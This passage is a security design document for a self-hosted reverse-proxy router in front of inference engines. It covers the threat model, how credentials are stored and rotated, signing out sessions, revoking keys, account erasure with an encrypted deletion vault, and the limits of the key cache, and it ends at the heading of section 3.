# Security

This document describes the security posture of the initial version of the router and the
knobs you can turn to harden it. It pairs with [`deployment.md`](deployment.md), which covers
the container, TLS, and Coolify setup. **§14 is the settings reference**: every security-relevant
setting, its default, whether it can be changed while running, and the section here that carries its
rule — read that table first when hardening a box, and read the sections for how each mechanism works.

The router is a reverse proxy that dials inference engines on your behalf and fronts them
with an OpenAI-compatible API. The two surfaces that matter most are therefore **who can
make the router dial a target** (server registration) and **what leaks through logs and
error responses**. Everything below maps to a concrete setting or code path.

---

## 1. Threat model

* **Client keys** are bearer tokens anyone holding them can use. They are the public-facing
  credential for `/v1`.
* **Server registration** lets an authenticated admin point the router at an `engine_url`.
  In *direct* mode the router connects to that URL server-side, so an unchecked URL is an
  SSRF pivot. In *tunnel* mode the router never dials the engine — the agent on the inference
  host dials the router — so direct-mode is the only SSRF surface.
* **Logs** are shipped to log pipelines. A secret written into a structured log field is a
  leak even if it never reaches a browser.
* **Error responses** must not echo internal detail, upstream bodies, or credentials.

---

## 2. Secrets and credential storage

| Credential | Shown | Stored as | Notes |
|---|---|---|---|
| Client key (`sk-lr-…`) | once, at creation | SHA-256 hash | plaintext is never persisted |
| Admin API token (`lr-admin-…`) | once, at creation | SHA-256 hash | Bearer auth for the admin REST API |
| Tunnel token (`tun-…`) | once, in the agent command | SHA-256 hash | per-server, regenerable |
| Upstream engine API key | never again | Fernet-encrypted at rest | encrypted with `engine_secret`; the stored value names its key id. For a tunnel server it is decrypted per request and delivered to that row's **own** agent over the tunnel — deliberate, see below |
| A deleted account's identity (#293) | only on an explicit, reason-stated admin read | Fernet-encrypted at rest | encrypted with its own `pii_secret`, purged at `deleted_account_pii_retention_days` (ceiling 90). The router's only decrypting route is `GET /admin/api/v1/users/{id}/pii-vault/identity`, and every read is logged — see the vault section below |
| Gotify app token (#110, #325) | never — the page shows a marker saying a value is set | Fernet-encrypted at rest | a runtime setting stored with #247's envelope under `engine_secret`, so it is re-encrypted by the engine-key rotation like any other stored credential. `GET /settings` reports it as `(set, hidden)` in all three of its maps, a config export drops the key, a whole-document import naming it is refused, and it is decrypted only inside the send that posts it as the `X-Gotify-Key` header — see §5 (#274) |
| A per-account notification channel (#683) | never — the page and the API show the scheme, host and port only | Fernet-encrypted at rest | `notify_channel.target_enc` and `.token_enc`, the same envelope and key as the row above. Which column holds the secret depends on the provider: a Discord webhook URL **is** the credential (its path is the whole secret, so the path is masked on every read), while a Gotify target is an ordinary base URL and the app token is the credential. Decrypted only inside the send that dials it, or inside the duplicate check that reads this account's own rows. No route, page or export returns either column |
| Session cookie (`lr_session`) | n/a | signed, not stored | itsdangerous `URLSafeTimedSerializer`, payload = user id + session epoch (#247) + issue stamp (#276) |
| CSRF token (`lr_csrf`) | n/a | double-submit cookie + form field | guards SSR forms only |
| Session epoch | n/a | one row in `sessionepoch` | rides in every cookie; bumping it refuses cookies that are still signed correctly |

All high-entropy secrets come from Python's `secrets` module, displayed exactly once, and stored
only as a hash (or encrypted, for upstream keys). The prefixed tokens — admin token, client key,
tunnel token — are `secrets.token_bytes(32)` encoded base64url without padding
(`security.new_token`); the bootstrap password, an ephemeral `session_secret` and the CSRF token use
`secrets.token_urlsafe`. There is no "reveal" endpoint.

"Displayed exactly once" covers the page too, and #675 closed the one place it did not: the keys
**list** had a **`Prefix` column** printing `key_prefix` — the scheme plus the first **eight
characters of the secret body** — on both the active and the revoked table. A partial display is
still a display of secret material, and "how much of it is safe" has no better answer than none, so
the column is gone rather than trimmed. The row is identified by the name the owner gave it and its
`#id`, which is what a reader needs to tell two keys apart anyway. A revoked key's opening
characters are no more recoverable than a live one's, so both tables lost the column.

`key_prefix` remains a **field on the row and on the REST/MCP surface**, where a caller can ask for
it deliberately. One page still renders it, on purpose: `/keys/{id}/config`, the snippets page,
prints the fragment beside the `export` line it tells the operator to paste, because that page is
where an operator who lost the mint response works out *which* of their keys a client is holding —
the reason the list has none. It is owner-or-admin gated, so the fragment reaches only the account
that owns the key. The rule #675 states is therefore the narrow one: **no partial display where
there is no reason for one**, not "no page anywhere prints a prefix".

#793's identify door is the narrow rule kept, not bent. An operator who lost a mint response could
compare the printed prefix on the snippets page by eye; the paste-a-key lookup answers the question
with the key's **name** and nothing of its value. The pasted value itself goes only into a hash —
no log line, no error message, no table, no database file byte — and every miss answers the same
`No such key.` whether the value was never a key or belongs to another account, with no timing
difference, so the door is not an oracle over the key table. It is an authenticated door for tracing
one's own keys: a key that exists but is not the caller's is "no such key", administrators included.
The lookup is bounded per account by `key_identify_limit_per_min` (`admin/login_guard.py`), charged
before the lookup and refunded when the value matches, so only misses cost.

### Why a tunnel server is handed its engine key over the tunnel (#283, won't fix)

For a tunnel server the router decrypts `engine_api_key_enc` per request and the credential travels
inside the `req` frame to that row's agent, which relays it to the local engine. That is deliberate,
and reviewing it again should not re-file the ticket. Three reasons:

- **The inference host already holds the credential.** An engine that requires a key is started with
  that key on the host that serves it (`vllm --api-key`, LM Studio's API-key setting). Delivering it
  to the agent adds a second reader on the machine that already has it, not a new machine.
- **Only the row's owner can receive it.** #243 made `engine_url`, the stored engine key and
  `regenerate-token` owner-only (`admin/server_authority.py`), so no other actor — an admin included
  — can mint the tunnel credential that would carry the key. An admin can still stop the server,
  because `revoke` mints nothing.
- **Rotation stays central.** Editing the key on the Settings page takes effect on the next request,
  with no agent restart. Giving the agent its own `ENGINE_API_KEY` would move rotation to a restart on
  every inference host and split one credential's authority across two places.

The agent does not persist or log it: `buncha_ai_tunnel/client.py` drops hop-by-hop headers and the
caller's cookies (`DROP_TO_ENGINE`, #950 — a session cookie for the router's own `/admin` has no job on
someone else's engine), refuses a frame that names anything other than a relative engine path or a verb
outside `GET POST PUT PATCH DELETE HEAD OPTIONS` (#960 — the client's base URL is the operator's engine
and httpx lets an absolute URL replace it, which would make the agent an SSRF proxy on their host), and
the only log on that path, `proxy_error`, records the exception text rather
than the headers. What this design does
*not* cover is a tunnel whose own link is plaintext — see `BUNCHA_AI_PUBLIC_URL` in
`docs/deployment.md`, which is what makes generated agent commands `wss://`, and #284 for warning about
unencrypted engine URLs in direct mode.

### Two secrets, one job each (#247)

`BUNCHA_AI_SECRET_KEY` used to do two unrelated jobs: it signed browser sessions *and* derived the
Fernet key for every server's upstream API key. Rotating it was therefore two incidents at once,
and neither failure named a cause. There are now two fields:

| Variable | Governs | Rotating it means |
|---|---|---|
| `BUNCHA_AI_SESSION_SECRET` | session, CSRF and flash cookies | every browser is signed out and CSRF tokens die; nothing else |
| `BUNCHA_AI_ENGINE_SECRET` | `Server.engine_api_key_enc` at rest | stored keys must be re-encrypted; nobody is logged out |
| `BUNCHA_AI_ENGINE_SECRET_PREVIOUS` | accepted-for-decryption list of retired engine secrets | nothing, until you remove an entry whose rows are all moved |

Generate one value each and keep them stable:

```bash
python -c "import secrets; print(secrets.token_urlsafe(48))"   # -> BUNCHA_AI_SESSION_SECRET
python -c "import secrets; print(secrets.token_urlsafe(48))"   # -> BUNCHA_AI_ENGINE_SECRET
```

Both are **environment-only**: not runtime settings, not the config API, never `Setting` rows, so a
secret cannot be persisted where a settings reset or a config export could reach it. Startup warns
loudly, in words that name the field, when the session secret is unset (`ephemeral_session_secret`),
when the engine secret is unset (`engine_secret_unset`, saying that stored upstream keys become
unreadable at the next restart), and when the retired `BUNCHA_AI_SECRET_KEY` supplied the session
secret (`session_secret_name_retired`). None of them refuses to boot: a throwaway dev instance stays
frictionless, but it cannot fail silently.

Stored upstream keys say which key produced them: `lrk1:<key-id>:<token>`, where the key id is a
short non-secret SHA-256 fingerprint (`security.wrap_key`). Version **0** is the derivation of the
session secret, which is what a row written before this split reports — so an upgrade rewrites
nothing and every pre-existing key still reads. The consequence is that a legacy row stays coupled
to the session secret until it is re-encrypted, so re-encrypting is the first thing to do after
upgrading.

### Rotating the engine secret

1. Set the new `BUNCHA_AI_ENGINE_SECRET` **and** put the old value in
   `BUNCHA_AI_ENGINE_SECRET_PREVIOUS` (a JSON list). Restart.
2. Re-encrypt: `POST /admin/api/v1/engine-keys/re-encrypt`, or "Re-encrypt stored keys now" on the
   Settings page. A background pass (`BUNCHA_AI_ENGINE_KEY_MIGRATE_INTERVAL_S`, default 30 s, and
   one pass at startup) also drains them on its own.
3. Read `GET /admin/api/v1/engine-keys` — or the Settings page's table — until the retired key id
   shows **zero** rows, then delete it from the previous list and restart.

Dropping an accepted key while rows still sit on it makes those servers' engine calls fail with
`500 server_misconfigured`, naming the server and this remedy. Rows whose key is already gone are
never rewritten (there is no plaintext left) and are reported as unreadable rather than as
"pending": the fixes are re-entering that server's engine key or restoring the secret. A router that
has lost a key still starts — refusing to boot would make it unfixable from its own UI.

### Rotating the session secret, and signing everyone out

Rotating `session_secret` invalidates every cookie by breaking its signature. When you want browsers
signed out **without** touching a credential — a leaked admin password, a restored database, or a
rotation where the old secret stays accepted — raise the **session epoch** instead:

- `POST /admin/api/v1/session-epoch`, or "Sign every browser out now" on the Settings page.
- `BUNCHA_AI_SESSION_EPOCH` at startup: a value different from the one last applied bumps the epoch,
  so a one-step rotation (new secret *and* a new epoch value in the environment) signs everyone out
  even though the old secret is still accepted. Restarting with an unchanged environment changes
  nothing.

The epoch is checked on every cookie read (`auth/sessions.py`), and it lives in its own table rather
than in `Setting` because `reset_runtime_settings()` deletes every settings row — a settings reset
must not sign the operator out. **Browsers only:** client keys, admin API tokens and tunnel agent
connections are separate credentials and stay usable.

### A password change signs out that account's browsers (#276)

The epoch is router-wide, so it is the wrong lever for one account: bumping it to evict one attacker
signs every other operator out too. A credential rotation therefore has its own, narrower cut-off —
`user.sessions_invalidated_at`, stamped on every path that changes an account's password:

- `POST /profile/password` (the account's own change, which also clears its now-dead cookie so the
  browser is not left sending it);
- `PATCH /admin/api/v1/users/{id}` with `password` (an administrator's reset — the path someone uses
  when they suspect a takeover of somebody else's account).

- `POST /profile/sign-out-all` (the Profile page's **Sign out all browsers** button, #1021): the
  same cut-off without changing the password, so every browser — and a copied cookie — is refused
  from its next request; admin API tokens and client keys stay valid.

Deactivating an account does **not** stamp it: since #292 a suspended account signs in and keeps
managing what it owns, so signing it out would be the lockout the ticket removed. Reactivating it
does stamp, for the mirror-image reason — a session may have been opened *during* the suspension,
and without the stamp it would carry on into the reactivated account with nobody having to sign in
again after the state changed.

The check itself is one comparison in `auth/deps.py`, where the user row is already loaded: a cookie
whose issue stamp is earlier than the cut-off is refused, signature and epoch intact. The cookie
reader stays database-free (#183's writer-slot rule) because the payload carries its own issue stamp
(`iat`, written at mint). Itsdangerous's signature timestamp is whole seconds and is used as the
fallback for cookies minted before this change — using it alone would refuse a sign-in that lands in
the same second as the password change, which is a legitimate new session, not an old one.

What a password change still does **not** touch: admin API tokens, client keys, and tunnel agents.
Those are separately revocable, and retiring them on a password change is a policy call about
credentials the account handed to other people — see #288's opt-in checkbox for that.

One deliberate non-stamp: logging in re-hashes the stored password when the hash predates a cost or
algorithm change (`needs_rehash`). That writes a better hash of the *same* password, so stamping there
would evict the account's other browsers for a bookkeeping upgrade.

### Retiring tokens and inference keys too — only on request (#288)

The browser half above is safe to do on every password change: a cookie belongs to the account holding
it. An admin API token and a client key are not that account's browser — they are credentials handed to
scripts, agents and inference clients, and stopping them while somebody does ordinary password hygiene
breaks working programs with no warning and no way to "log in again" (a script cannot re-authenticate
itself; only the owner can mint a replacement key). So the bearer half is **opt-in at the moment of the
change**:

- the Profile page's change-password form carries **"Require all clients to log in again"**, off by
  default;
- `PATCH /admin/api/v1/users/{id}` carries the same option as `require_reauthentication` (default
  `false`), and answers how many tokens and keys it retired.

Ticked, `user.credentials_invalidated_at` is stamped, and every admin API token and client key that
account created **before** that stamp is refused at its resolution point — `auth/deps.py` for tokens,
`auth/keys.py` for keys. Nothing is deleted: the rows survive, so per-key statistics and
`RequestLog.key_id` attribution keep working (#168's reason for keeping revoked keys). A token answers
`401` with a detail naming `POST /admin/api/v1/tokens` and the **Tokens** page where its replacement is
minted (#347); a key answers the usual `401 invalid_api_key`, because a door that announces "this key
was revoked" to whoever presents it is a revocation oracle.

Client keys resolve through a 60-second cache, so the change path calls `evict_user_keys(user_id)` and the
acting worker stops serving a retired key immediately — the same #168 pattern as the disable path. It
evicts **that account's** cached principals rather than flushing the cache: a password change is something
any account may do to itself, and a whole-cache flush there is a way for any account to make every other
caller pay a database read for the rest of the window (#449). Other
workers of a multi-worker deployment stay bounded by that TTL. Admin tokens are read from the database
per request, so they die on the next request.

An administrator resetting **somebody else's** account with the box ticked has the blast radius of
revoking a tunnel token, so it follows #243: an `accountedit` row naming the actor and counting what
stopped (read it at `GET /admin/api/v1/users/{id}/edits`), a notification to the owner, and a line on
that account's Profile page. A self-inflicted change records nothing, because there is nobody to tell.

Deliberately absent: a boot-time equivalent of `BUNCHA_AI_SESSION_EPOCH`. There is no cookie to force,
and a stamp written at startup would silently invalidate credentials on every restart. No new setting
either — the option belongs to the one form that changes a password.

### The env file is never a file surface (#195)

The router reads `BUNCHA_AI_*` values from a `.env` in its working directory at startup
(pydantic-settings `env_file=".env"`), and scrapers hunt for exactly that file on self-hosted
sites. The app exposes exactly one static surface — `/static`, confined to its own directory
(`main.py`) — and no route reads the working tree, so `.env`, `data/buncha_ai.db`, `.git/` and
config files are not reachable over HTTP: they answer the generic `404`.
`tests/test_env_probe_hardening.py` pins that permanently — a scraper's path battery, the
percent-encoded `/static` traversal forms a scraper actually puts on the wire, the public
`/openapi.json` / `/docs` / `/redoc` surfaces, and rejected-credential and settings-validation
envelopes — each response searched for a sentinel value planted in the app's working directory.
A later change that mounts the working tree therefore fails on leaked **content**, not on a status
code that happens to have changed.

The same battery runs against a **live deployment**, which is where this guarantee actually breaks: not
in the app, but in a proxy or static handler in front of it that answers these paths itself. That is
`scripts/loadtest`'s `secprobe` mode (#195), and it is the step the routine security review (#105) and
the live penetration run (#106) execute:

```bash
uv run python -m scripts.loadtest secprobe --base-url "$BASE" --json-out secprobe.jsonl
```

It sends GET and HEAD only — no client key, no inference — and prints a verdict per path plus a
`RESULT: PASS|FAIL` line, exiting non-zero on any finding. `--json-out` writes the record an operator
attaches to the run, so a security pass that was skipped is visible rather than assumed
(#195 comment 5303). Both halves read one path list, so a path added for a live run is asserted against
the app too.

### Wiping secrets on deletion

Deleting a server, user, or (since #168 gap 2) virtual model is a **soft tombstone** (§16.8),
not a hard delete — analytics history is preserved — but every secret attached to the entity
is wiped at tombstone time:

- **Server:** `tunnel_token_hash`, the encrypted `engine_api_key_enc`, and `engine_url` are
  cleared (the friendly name is kept). A tombstoned server's agent token can no longer
  reconnect, and its dial target is gone.
- **User:** `username` is replaced with a unique `deleted-<id>-<rand>` tombstone, `email` is
  cleared, and `password_hash` is replaced with a well-formed but unknown hash so the
  account can never be re-authenticated. `is_admin`/`is_active` are cleared as well, and
  `deleted_at` is stamped — which is what makes every credential inert. Since #292 the auth layer
  reads `deleted_at`, not `is_active`, for that decision: a *merely suspended* account now signs in
  and keeps its admin token resolving, so only deletion means "credential-inert" (§4).
- **Virtual model (#168 gap 2):** pools carry no secrets, so tombstoning stamps `deleted_at`
  and wipes every `ProfileUser` grant row (and, when the *owner's account* is deleted, also
  the tombstoned account's grants on foreign pools). A tombstoned pool resolves for nobody,
  releases its `(owner, name)` slot, and shows only as a badged tombstone card on the
  Virtual page.

There is no permanent-purge path in v1; tombstoned rows are hidden from routing and shown
badged in the admin UI. The one exception is the deletion vault (#293): the copy of the identity this
anonymization destroys is kept encrypted for a bounded window and *is* deleted when it closes, because
a copy of personal data with no end date is the thing this table must not become (§2's vault section).

### Disabling is a routing control, not an access revocation (#245)

`enabled = False` — set per server (#33) — removes routing eligibility and **cuts** what was already
heading here (#406, reversing #124): parked callers are released (awarded another server where one can
serve them, ended with `503 server_offline` where none is) and the machine's conversation residency ends,
while the one request already running keeps its slot and finishes untouched. It does **not** revoke
anything: the server's tunnel agent keeps its connection. It does stop **asking** (#937, ruling A) — the
health loop probes only an enabled server and is the router's only periodic discovery caller, so a
disabled machine receives no request, no health check and no model refresh. That silence is the point: an
operator may be keeping a room quiet, and a probe would spin the engine up. Its status therefore stays
put, its `last_seen_at` stops moving, and its model rows are whatever discovery last wrote before the
switch. Because the status stays put, the admin UI
says the stop separately: a second badge beside it reads `disabled`, `guard off` (#277) or
`address off` (#289), on the Servers card and on the Dashboard, Servers and Analytics stats tables
(#348), and the dashboard's live poll refreshes it rather than painting the row back to online
(#120). A scripted caller reads the same fact from `enabled` on the server row and the analytics rows.
That is the adopted answer, deliberately consistent with the switch being about routing rather than about
the socket. What it does promise on the way back is a fresh answer whenever one can be had: an enable
re-asks the engine what *Refresh models* asks when the engine can answer (#328, #636, #1044) — always for a
direct row, and for a tunnel row while its agent is connected. With a tunnel agent away there is nobody to
ask, so that enable succeeds and the row keeps what its agent last reported until it reconnects or someone
presses *Refresh models*.

A deactivated **account** is a different control, and since #292 it is not this one applied en masse:
it used to cascade `enabled = False` onto every live server of the account (#142), which meant a
reactivation could not tell a server its owner had switched off from one the suspension had switched
off. What happens instead is in §4 ("What suspending an account stops, and what it does not").

The controls that actually sever an inference host are `revoke`, `regenerate-token` (the old token
stops authenticating at the next handshake), and delete — a tombstone also closes the live socket
(#168 gap 1). Reach for those, not the switch, when the point is to stop a host rather than stop
traffic. A suspension is not one of them either: it stops routing to a host, and leaves its agent
connected (#292).

**"Next handshake" means next admission, not next TCP connection (#948).** `/tunnel` authenticated the
bearer token *before* `accept()`, then waited up to 10 s for the agent's `hello` frame, and registered
whatever arrived. A revocation can land inside that wait, and the close-on-revoke path looks in the
connection registry — where a socket that has not said `hello` has never appeared. So a peer holding a
token that had just been revoked or rotated sent `hello` at the end of the wait, was registered, and the
server was marked online; after a rotation it displaced the agent the new token had been minted for,
because `register()` is one-connection-per-server and closes what it replaces. The handler therefore
repeats the same token lookup after `hello` and registers only a row that still exists and still matches
this socket: the credential is checked at the moment it buys something, not only at the moment the
connection is politely accepted. `tests/test_tunnel_revoked_token_registration.py` pins both switches, the
displacement, and the control that a current token still gets its `welcome`.

### Erasing an account, by its owner or by an administrator (#294)

A suspension (§4) stops an account's work and leaves its rows. Only deletion removes the identity the
router keeps about it — the username, the email, the password hash, every credential — so the privacy
right "delete my account and my records" needs a path an administrator does not have to perform. Before
#294 there was none: `DELETE /admin/api/v1/users/{id}` refused `user.id == admin.id`, and the Profile
page offered only a password change. There are now two entry points and **one** cascade:

- **`POST /admin/api/v1/users/me/delete`** — the account erasing itself with an admin API token *or* a
  session cookie. It depends on `require_user`, not `require_admin` and not `require_active_account`, so
  a **suspended** account reaches it: that is #292's whole reason for leaving the sign-in door open.
  `/me` is the caller, so a credential can erase only the account it belongs to, however much authority
  its holder has elsewhere.
- **`POST /profile/delete`** — the same act from the Profile page, with the consequence written out
  above the button and a ticked confirmation. On success it clears the session cookie on the response
  (the cascade makes the account inert, and a live cookie in the browser would keep being sent to routes
  that now answer 401) and flashes on `/login`.
- **`DELETE /admin/api/v1/users/{id}`** and the Users page's delete row — an administrator erasing
  *somebody else*, unchanged except for the sentence it reports. A self-delete through the admin route is
  refused with a pointer to `POST /users/me/delete` rather than a flat "no".

All three call `admin/account_lifecycle.delete_account`, which runs #168's `deactivate_user` unchanged.
Two cascades would mean one of them forgetting to revoke a key, drop a grant row or close a tunnel
socket, and "deleted" would come to mean two things. What that cascade does:

- **`password_hash` is replaced with a well-formed but unknown hash**, `email` cleared, `username`
  replaced by the `deleted-<id>-<rand>` tombstone, `is_admin`/`is_active` cleared, `deleted_at` stamped —
  which is what makes admin API tokens, client keys and browser sessions inert (§2 "Wiping secrets on
  deletion"), and what `auth/deps.py` reads.
- **Client keys are revoked, not deleted**, and **servers and virtual models are tombstoned, not
  removed**, so `ServerMetrics` and `RequestLog` keep their attribution and the §9 foreign keys are never
  orphaned. Grant rows (`ServerUser`, `ProfileUser`) go, and the live tunnel sockets close (#168 gap 1) —
  an erased account's agent cannot reconnect, unlike a suspended one. The erasure drops that account's
  entries from the process-local key cache (`evict_user_keys`) **after the cascade commits**, beside the
  parked-owner flush #395 already puts there, so the keys stop on the worker that performed the erasure
  at once without discarding any other account's cached principal (#449); other workers of a
  multi-worker deployment stay bounded by the ≤60 s lookup TTL below. Evicting *inside* the cascade was
  #959: that function never commits, and the work between its eviction and its caller's commit — the
  argon2 hash for the tombstone's unusable password, then every server and pool tombstoned and the grant
  rows deleted, each an await — was a window wide enough for a concurrent `/v1` request to read the
  still-unrevoked key and cache the principal again for the full TTL. A cache flush that lands before
  the fact it protects is visible is not a flush; it is a miss with extra steps.
- **What happens to work in progress is the tombstone's semantics, and they are harsher than the
  switch's.** Tombstoning is a *disappearance* event: a tunnel server's running **and** queued requests
  end with its socket, because the endpoint fails them on disconnect (`fail_all`, then `fail_server`) —
  including the queued ones another server could have served, which is precisely what #406's cut keeps
  alive when a row is merely switched off. A direct server's in-flight request is not cancelled by
  anything here and completes normally — the erasure removes the account's *ability to start* work, not a
  request already on its way to an engine. The Profile page states this rather than promising a graceful
  finish the tunnel path does not have.
- **Nothing is purged.** There is no permanent-purge path in v1: the account row, its metrics and its
  request rows outlive it, because analytics history is not the account's identity. Request rows store
  usage as token counts, not prompts, so what erasure has to remove is identity and address, not traffic.
  The one thing that *is* purged is the vault row described below, and it is purged on a clock.

**The password is the proof, not the credential.** A bearer token or a cookie is an account's *access*,
and this act has no undo, so access alone is not evidence the person holding it wants it. Both self
routes re-verify `password` before anything runs; a blank or wrong password answers one identical refusal
(`SELF_DELETE_REFUSAL`) and writes nothing — including the session, because an attempt is not an act. The
check runs against the caller's own row and says nothing about any other account, so the route cannot be
probed for whether an account exists or has a usable password (#261's constant-cost rule).

**Guards.** The last-active-admin rule (§10.4) applies to an erasure exactly as to a disable: the only
active administrator cannot erase itself, because the router would be left with nobody who can administer
it. The Profile page shows that constraint instead of rendering the form, so a sole admin learns it
before clicking rather than from a 400 afterwards; the REST route answers `409`. An already-deleted target
answers `410` (REST) or a flash (page).

**What the record says, and what it must not.** An erasure is recorded like #288's revocation and #292's
suspension — an `accountedit` row with `kind = account_deleted`, read at
`GET /admin/api/v1/users/{id}/edits` — but a deletion is the one act whose actor may be the account being
erased. For that case `actor_name` is stored as **`self`**, not copied from the username: the cascade has
just replaced that name with a tombstone marker, and printing it in the account's own history row would
put back the identity the act removed. An administrator's delete copies the administrator's real username
as before, because "who did this to me" is the question the row exists to answer, and the username is
copied rather than joined so an account renamed or deleted later cannot rewrite history (#66).

The `account_deleted` notification has **no username field**, in its payload or its headline, for the
same reason: a notification channel is exactly where a copy of the erased identity would reappear — a
chat bridge, a provider's log, a mailbox. Its audience is not the erased account, which is gone, but the
people left routing against servers it owned, so the event names **those servers** instead (server names
survive the cascade on purpose, #168) and says whether the owner left or an administrator removed them.
Like the other account-act events it has no `_EVENT_FLAGS` switch — an announcement that could be muted
from the page performing the act is not an announcement (#288, #292).

A tombstoned server also carries its own record (#299): one `serveredit` row with `source = cascade` per
machine the cascade stopped, naming the administrator who performed the erasure and saying the tombstone
came with the account. Deleting a server through its own route has always written that row; deleting its
owner did not, so a machine's trail read "no administrator has changed this server" at the moment it had
lost its engine secrets, its model rows and its routes. The per-server notice is suppressed for these
rows — the act announces itself once, above — and an account erasing itself writes none, because
`record_edit` records nothing when the actor owns the server (#294's rule). A suspension writes no
per-server row at all, and none can: #292 removed the fleet-wide `enabled = False` write, so a
suspension changes no server row to record (§4).

One deviation worth knowing when you answer a support question: `tombstone_server` deletes the server's
`ServerModel` rows, so a grantee of an erased account's server sees `404 model_not_found` rather than the
`403 owner_disabled` a suspension produces (§4, §9). The attribution for *why* is in the `account_deleted`
notification and the audit row, not in the inference error — a 404 says "this catalog entry is gone",
which is true, and does not name an account to a caller who has no need to know one.

One table outlives the rows this cascade anonymizes, and it is the one that was built to:
`requestdaystats` (#716) holds each day's request, error, token and wait totals per machine and model,
folded by the retention job in the same transaction that deletes the raw rows. It carries no account, no
key, no conversation id and no source address, so an erasure has nothing to do there and a subject's
history really does end at the cascade — the aggregate that survives is a day's volume, which is not a
record of anybody. That is also why `GET /admin/api/v1/analytics/history` is admin-only: there is no
account column to scope a non-admin's view by, so any fleet-wide figure would be another account's
traffic.

No setting was added by #294, so its own commit left the settings-count signposts in
`docs/deployment.md` alone; they moved afterwards because #293 added the vault's retention window and
its secret.

### The deletion vault (#293): what an erasure keeps, for how long, and who may read it

**Purged is not "never existed".** An erasure anonymizes the account's own rows immediately — and,
when `BUNCHA_AI_PII_SECRET` is configured, it first copies the identity that anonymization destroys
into one encrypted row: the username, the email, the source addresses that account's requests arrived
from, the labels its owner gave their client keys, and counts. That row is the router's only remaining
record of who the subject was, and it is what an abuse investigation opened after an erasure reads.
Say so plainly when you answer an erasure request: identity persists, encrypted and admin-only, for
`deleted_account_pii_retention_days` (default **30 days**), and then the retention job deletes the row.

Why a window rather than immediate erasure. GDPR prescribes no period for this: Article 5(1)(e) asks
for a retention period that is documented, purpose-driven and actually enforced, and Recital 49
recognises security processing as a legitimate purpose. A router that keeps source addresses and key
labels for traffic it has already logged has, in practice, no way to attribute abuse to an account the
moment that account is deleted — the tombstone keeps `RequestLog` attributed by id, but nothing that
says who held it. The window is the narrow form of that capability: enough time to investigate, no
more, with an upper bound written in code rather than in prose.

**The bound is 90 days, in code.** `deleted_account_pii_retention_days` is runtime-editable between 0
and `PII_RETENTION_CEILING_DAYS` (90). The ceiling is the CCTV-class upper bound a security-processing
justification supports without an incident-specific case, so it is the most an operator may choose
anywhere — including the environment, where a larger value is clamped rather than obeyed — and raising
one account's row past it is not possible either: a hold defers *that subject's* purge, it does not
extend the ceiling for anyone else. `0` turns the vault off, which restores #292's immediate,
unrecoverable erasure and purges rows already written on the next retention run.

**Its own secret, and the reason it is separate.** The vault encrypts under `BUNCHA_AI_PII_SECRET`,
not `BUNCHA_AI_ENGINE_SECRET` (#247's Fernet and key-id machinery, the same `lrk1:<key-id>:<token>`
envelope). Coupling the two would mean a credential rotation silently moves personal data onto a key
the rotation's drain does not re-encrypt — the drain's whole purpose is server credentials, and it
would not know to touch this table. Unset, there is no vault and no plaintext fallback: an erasure
anonymizes and keeps nothing, and logs `pii_vault_skipped` so the absence is explainable afterwards.
Rows name the key id that produced them, so a row this process cannot read *reports* that, naming the
key it wants, instead of crashing or reading as "nothing was kept".

**Reads are the sensitive half, so they are one route.** `GET /admin/api/v1/users/{id}/pii-vault`
reports existence, age, expiry, hold, read count and the key id with **no decrypting**;
`GET …/pii-vault/identity?reason=…` is the router's only decrypting route, admin-only, and it requires
a stated reason (3–300 characters) that is logged in `pii_vault_read` beside the acting admin and the
subject. The row's `read_count` advances on every attempt, including a failed decrypt, because an
attempt is a fact worth seeing. **The length bound is the only thing enforced** (#389): a hold posted
with the reason `because` is accepted, stored, and reported back verbatim. A word list is deliberately
not checked in — one step around it is `"abuse"`, and it would push whoever holds a real incident toward
padding it with filler to get past a length-of-English test. What makes a thin reason expensive is the
audit trail: `pii_vault_held`, `pii_vault_read` and the hold row itself each name the acting admin
beside the reason, so whoever decides whether to clear the hold can see what they were given, and an
accountability that reads as a machine's rule invites a bug report when someone's test posts `because`
and gets a 200. A vault row appears in no listing page, no notification, and no config
export (`docs/admin-api.md` §5 documents the four routes): the Users page keeps showing the anonymized
projection, and nothing in the admin HTML or `admin/config_io.py` touches the table — asserted in
`tests/test_deletion_vault.py` so a future page cannot quietly put PII in a listing.

**What the vault never holds is traffic.** `RequestLog` stores token counts and not prompt bodies, and
the vault copies none either: a row says who an account was and where its requests came from, not what
it asked for. **Which requests "came from" means the ones the ledger had committed.** The vault selects
addresses from committed `RequestLog` rows, and `routing/log_writer.py` bulk-inserts those rows on a
two-second loop, so an account erased within that window of its last request keeps an identity row with
no addresses — measured on one instance with one variable: erase 3.5 s after the traffic and the row
holds `addresses=['127.0.0.1']` with `counts={'requests': 6}`; erase immediately after two completions
that both returned 200 and it holds `addresses=[]` with `counts={'requests': 0}` (#389's second finding).
An empty `addresses` on a recently-active account therefore means *as far as the ledger knew*, not
*never any traffic* — the difference between clean and unknown, which the reader has to know before
acting on it. The fix is not to make a GDPR-motivated delete wait behind the request path's write queue.
A database backup therefore carries the vault, and `docs/deployment.md` §8's restore
runbook states the two consequences: a restore under another `BUNCHA_AI_PII_SECRET` cannot read the
rows, and restoring an older file brings back identities the purge had already deleted.

### Credential invalidation and the ≤60 s key-cache window (#168)

Client-key authentication rides a process-local cache (`auth/keys.py`, TTL **60 s**) so
requests need no DB round-trip. Successful authentications are cached, and a cached hit
short-circuits the DB check that rejects revoked keys and inactive owners — so revocation
is only real once caches are flushed. **Every path that invalidates a credential flushes
it**: key revoke (REST and SSR), and account *suspension* as well as *delete* (the disable
flush landed with #168 gap 4). A **server** tombstone
flushes nothing, and does not need to: the cached principal carries no server facts — key
id, account, priority, privacy mode, admin flag (`auth.keys.KeyPrincipal`) — and which
servers a key may route to is read from the database on every request, so a deleted server
stops being a candidate immediately whatever the cache holds. The TTL bounds *credential*
revocation only, and only for the worker that handled the admin call — see the
deployment-mode split below.

The bound differs by deployment mode:

- **Single-worker (the v1 default, §2.3):** the flush covers the whole router — disable,
  revoke, and delete take effect **immediately**.
- **Multi-worker:** each worker keeps its own cache and `clear_key_cache()` only reaches
  the worker that handled the admin call. Other workers' entries age out on their own, so
  invalidation across processes is **bounded at ≤60 s**.

During that residual window a suspended account's keys still authenticate, and the only
work they can cause is on servers **other** accounts shared to them — those owners are live,
so their machines stay in the candidate list. Nothing of their own is reachable even with a
stale cache: routing rebuilds the candidate list from the database per request and consults
each server owner's live account state (§4, #292), so the parked fleet is absent whatever the
cache holds. A reactivation needs no flush at all, since a refused key is never cached and
the next lookup is already honest (#292). The bound is pinned by a test in
`tests/test_auth.py`.

---

## 3. First-boot admin and the generated password

